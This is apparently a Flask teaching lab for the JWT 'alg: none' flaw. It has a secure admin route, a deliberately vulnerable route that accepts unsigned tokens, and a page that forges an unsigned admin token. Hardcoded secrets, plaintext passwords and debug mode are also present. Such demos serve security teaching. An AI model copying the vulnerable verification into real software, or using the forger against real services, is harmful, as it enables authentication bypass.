from flask import Flask, request, jsonify
import jwt
from flask import Flask, request, jsonify, render_template, render_template_string
import base64
import json

app = Flask(__name__)

SECRET_KEY = "supersecret123"

users = {
    "yacin": {"password": "pass123", "role": "user"},
    "admin": {"password": "adminpass", "role": "admin"}
}

@app.route("/login", methods=["POST"])
def login():
    data = request.json
    username = data.get("username")
    password = data.get("password")

    user = users.get(username)
    if not user or user["password"] != password:
        return jsonify({"error": "invalid credentials"}), 401

    payload = {"username": username, "role": user["role"]}
    token = jwt.encode(payload, SECRET_KEY, algorithm="HS256")
    return jsonify({"token": token})

@app.route("/admin", methods=["GET"])
def admin():
    auth_header = request.headers.get("Authorization", "")
    token = auth_header.replace("Bearer ", "")

    try:
        decoded = jwt.decode(token, SECRET_KEY, algorithms=["HS256"])
    except jwt.InvalidTokenError:
        return jsonify({"error": "invalid token"}), 401

    if decoded.get("role") != "admin":
        return jsonify({"error": "forbidden"}), 403

    return jsonify({"message": f"Welcome admin {decoded['username']}"})


@app.route("/admin-vulnerable", methods=["GET"])
def admin_vulnerable():
    auth_header = request.headers.get("Authorization", "")
    token = auth_header.replace("Bearer ", "")

    unverified_header = jwt.get_unverified_header(token)
    alg = unverified_header.get("alg")

    try:
        if alg == "none":
            decoded = jwt.decode(token, options={"verify_signature": False}, algorithms=["none"])
        else:
            decoded = jwt.decode(token, SECRET_KEY, algorithms=["HS256"])
    except jwt.InvalidTokenError:
        return jsonify({"error": "invalid token"}), 401

    if decoded.get("role") != "admin":
        return jsonify({"error": "forbidden"}), 403

    return jsonify({"message": f"Welcome admin {decoded['username']}"})

@app.route("/login-page", methods=["GET", "POST"])
def login_page():
    if request.method == "GET":
        return render_template("login.html")

    username = request.form.get("username")
    password = request.form.get("password")

    user = users.get(username)
    if not user or user["password"] != password:
        return "<h3>Invalid credentials</h3><a href='/login-page'>Back</a>"

    payload = {"username": username, "role": user["role"]}
    token = jwt.encode(payload, SECRET_KEY, algorithm="HS256")

    return render_template_string("""
    <html><head><style>
      body { font-family: Arial, sans-serif; background: #f4f4f4; padding: 40px; }
      .box { background: #fff; max-width: 700px; margin: auto; padding: 30px; border-radius: 10px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }
      textarea { width: 100%; padding: 10px; border-radius: 5px; border: 1px solid #ccc; font-family: monospace; }
      a { display: inline-block; margin-top: 15px; color: #2563eb; text-decoration: none; }
    </style></head>
    <body>
      <div class="box">
        <h2>Logged in as {{ username }}</h2>
        <p><b>Your token (role: {{ role }}):</b></p>
        <textarea rows="4" readonly>{{ token }}</textarea>
        <br>
        <a href="/test-page">Go test this token against admin routes →</a>
      </div>
    </body></html>
    """, username=username, role=user["role"], token=token)

@app.route("/test-page", methods=["GET", "POST"])
def test_page():
    result = None
    if request.method == "POST":
        token = request.form.get("token").strip()
        route = request.form.get("route")
        target = "http://127.0.0.1:5000" + route

        import requests
        resp = requests.get(target, headers={"Authorization": f"Bearer {token}"})
        result = f"Status: {resp.status_code}\n\n{resp.text}"

    return render_template_string("""
    <html><head><style>
      body { font-family: Arial, sans-serif; background: #f4f4f4; padding: 40px; }
      .box { background: #fff; max-width: 700px; margin: auto; padding: 30px; border-radius: 10px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }
      textarea { width: 100%; padding: 10px; border-radius: 5px; border: 1px solid #ccc; font-family: monospace; }
      label { display: block; margin: 8px 0; }
      button { padding: 10px 20px; background: #2563eb; color: #fff; border: none; border-radius: 5px; cursor: pointer; margin-top: 10px; }
      button:hover { background: #1d4ed8; }
      pre { background: #f0f0f0; padding: 15px; border-radius: 5px; overflow-x: auto; }
      a { display: inline-block; margin-top: 15px; color: #2563eb; text-decoration: none; }
    </style></head>
    <body>
      <div class="box">
        <h2>Test a token</h2>
        <form method="POST">
            <textarea name="token" rows="4" placeholder="Paste token here"></textarea>
            <label><input type="radio" name="route" value="/admin" checked> Secure route (/admin)</label>
            <label><input type="radio" name="route" value="/admin-vulnerable"> Vulnerable route (/admin-vulnerable)</label>
            <button type="submit">Test</button>
        </form>
        {% if result %}
        <h3>Result:</h3>
        <pre>{{ result }}</pre>
        {% endif %}
        <a href="/login-page">← Back to login</a>
      </div>
    </body></html>
    """, result=result)

@app.route("/attack-page", methods=["GET", "POST"])
def attack_page():
    forged_token = None
    if request.method == "POST":
        def b64url_encode(data):
            return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

        username = request.form.get("username", "yacin")
        header = {"alg": "none", "typ": "JWT"}
        payload = {"username": username, "role": "admin"}

        header_b64 = b64url_encode(json.dumps(header).encode())
        payload_b64 = b64url_encode(json.dumps(payload).encode())
        forged_token = f"{header_b64}.{payload_b64}."

    return render_template_string("""
    <html><head><style>
      body { font-family: Arial, sans-serif; background: #f4f4f4; padding: 40px; }
      .box { background: #fff; max-width: 700px; margin: auto; padding: 30px; border-radius: 10px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }
      input, textarea { width: 100%; padding: 10px; border-radius: 5px; border: 1px solid #ccc; box-sizing: border-box; font-family: monospace; }
      button { padding: 10px 20px; background: #d97706; color: #fff; border: none; border-radius: 5px; cursor: pointer; margin-top: 10px; }
      button:hover { background: #b45309; }
      a { display: inline-block; margin-top: 15px; color: #2563eb; text-decoration: none; }
    </style></head>
    <body>
      <div class="box">
        <h2>Forge an admin token</h2>
        <form method="POST">
          <input type="text" name="username" placeholder="username (e.g. yacin)" value="yacin">
          <button type="submit">Forge token (alg: none)</button>
        </form>
        {% if forged_token %}
        <h3>Forged token (role: admin, no signature):</h3>
        <textarea rows="4" readonly>{{ forged_token }}</textarea>
        <a href="/test-page">Go test this token →</a>
        {% endif %}
      </div>
    </body></html>
    """, forged_token=forged_token)

if __name__ == "__main__":
    app.run(debug=True, port=5000)